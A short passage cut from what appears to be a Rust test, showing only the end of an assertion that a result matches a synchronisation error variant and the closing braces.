        Err(Error::Sync(_))
    ));
}
